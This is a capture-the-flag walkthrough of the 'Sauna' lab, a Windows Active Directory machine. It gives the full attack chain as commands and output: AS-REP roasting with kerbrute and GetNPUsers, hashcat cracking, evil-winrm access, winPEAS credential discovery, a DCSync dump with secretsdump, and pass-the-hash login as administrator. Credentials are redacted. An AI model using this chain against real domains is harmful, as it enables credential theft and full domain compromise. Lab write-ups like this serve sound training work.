# Sauna

## Goal

Deduce the vulnerability, exploit it to gain access, then escalate privileges

---

## Steps

---


```
nmap -sC -sV [TARGET_IP]
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-21 16:07 EDT
Nmap scan report for [TARGET_IP]
Host is up (0.0077s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: Egotistical Bank :: Home
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-08-22 03:07:48Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL
0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: EGOTISTICAL-BANK.LOCAL
0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: SAUNA; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-08-22T03:07:49
|_  start_date: N/A
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 51.12 seconds
```


```
smbmap -H [TARGET_IP]
```


```
enum4linux [TARGET_IP]
```

Found names on the website, so put them all in file then used this tool to make possible usernames


```
./username-anarchy -i names.txt > users.txt
```


Then I used Kerbrute to look for a valid username from the list and got this unexpected result


```
kerbrute userenum -d EGOTISTICAL-BANK.LOCAL --dc [TARGET_IP] users.txt


    __             __               __                                                                 │
   / /_____  _____/ /_  _______  __/ /____                                                             │
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \                                                            │
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/                                                            │
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                                             │
                                                                                                       │
Version: dev (n/a) - 08/21/26 - Ronnie Flathers @ropnop                                                │
                                                                                                       │
2026/08/21 17:00:38 >  Using KDC(s):                                                                   │
2026/08/21 17:00:38 >   [TARGET_IP]:88                                                               │
                                                                                                       │
2026/08/21 17:00:38 >  [+] [INITIAL_USER] has no pre auth required. Dumping hash to crack offline:             │
[ASREP_HASH_ETYPE18] │
2026/08/21 17:00:38 >  [+] VALID USERNAME:       [INITIAL_USER]@EGOTISTICAL-BANK.LOCAL                         │
2026/08/21 17:00:38 >  Done! Tested 88 usernames (1 valid) in 0.092 seconds
```



```
GetNPUsers.py EGOTISTICAL-BANK.LOCAL/[INITIAL_USER] -dc-ip [TARGET_IP] -no-pass -request               │
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies                                  │
                                                                                                       │
[*] Getting TGT for [INITIAL_USER]                                                                             │
[ASREP_HASH_ETYPE23] │
```


```
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt.gz

Dictionary cache hit:                                                                                                 │
* Filename..: /usr/share/wordlists/rockyou.txt.gz                                                                     │
* Passwords.: 14344385                                                                                                │
* Bytes.....: 53357329                                                                                                │
* Keyspace..: 14344385                                                                                                │
                                                                                                                      │
[ASREP_HASH_ETYPE23]: │
[INITIAL_PASSWORD]                                                                                                          │
                                                                                                                      │
Session..........: hashcat                                                                                            │
Status...........: Cracked                                                                                            │
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)                                                               │
Hash.Target......: [ASREP_HASH_ETYPE23] │
Time.Started.....: Fri Aug 21 17:21:29 2026 (6 secs)                                                                  │
Time.Estimated...: Fri Aug 21 17:21:35 2026 (0 secs)                                                                  │
Kernel.Feature...: Pure Kernel                                                                                        │
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt.gz)                                                         │
Guess.Queue......: 1/1 (100.00%)                                                                                      │
Speed.#1.........:  1711.3 kH/s (0.82ms) @ Accel:512 Loops:1 Thr:1 Vec:8                                              │
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)                                         │
Progress.........: 10539008/14344385 (73.47%)                                                                         │
Rejected.........: 0/10539008 (0.00%)                                                                                 │
Restore.Point....: 10536960/14344385 (73.46%)                                                                         │
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1                                                                 │
Candidate.Engine.: Device Generator                                                                                   │
Candidates.#1....: [PASSWORD_CANDIDATE_1] -> [PASSWORD_CANDIDATE_2]                                                                      │
                                                                                                                      │
Started: Fri Aug 21 17:21:28 2026                                                                                     │
Stopped: Fri Aug 21 17:21:37 2026
```


user - [INITIAL_USER]
pass - [INITIAL_PASSWORD]


Then I did


```
evil-winrm -i [TARGET_IP] -u '[INITIAL_USER]' -p '[INITIAL_PASSWORD]'
```

And found the user flag.


Then I uploaded winPEAS to Pwnbox, then upload it to evil-winrm, then I run it
and found the credentials

[SERVICE_USER]
[SERVICE_PASSWORD]

Then I make a BloodHound file using


```
bloodhound-ce-python -d EGOTISTICAL-BANK.LOCAL -u [SERVICE_USER] -p '[SERVICE_PASSWORD]' -c all -ns [TARGET_IP] --zip
```


Then BloodHound showed DCSync was the vulnerability, so I did


```
secretsdump.py 'EGOTISTICAL-BANK.LOCAL'/'[SERVICE_USER]':'[SERVICE_PASSWORD]'@'[TARGET_IP]' -just-dc-user [ADMIN_USER]
```


And got the credentials

user - [ADMIN_USER]
NT Hash - [ADMIN_NT_HASH]


So next I did


```
evil-winrm -i [TARGET_IP] -u '[ADMIN_USER]' -H '[ADMIN_NT_HASH]'
```


Then found the root flag.
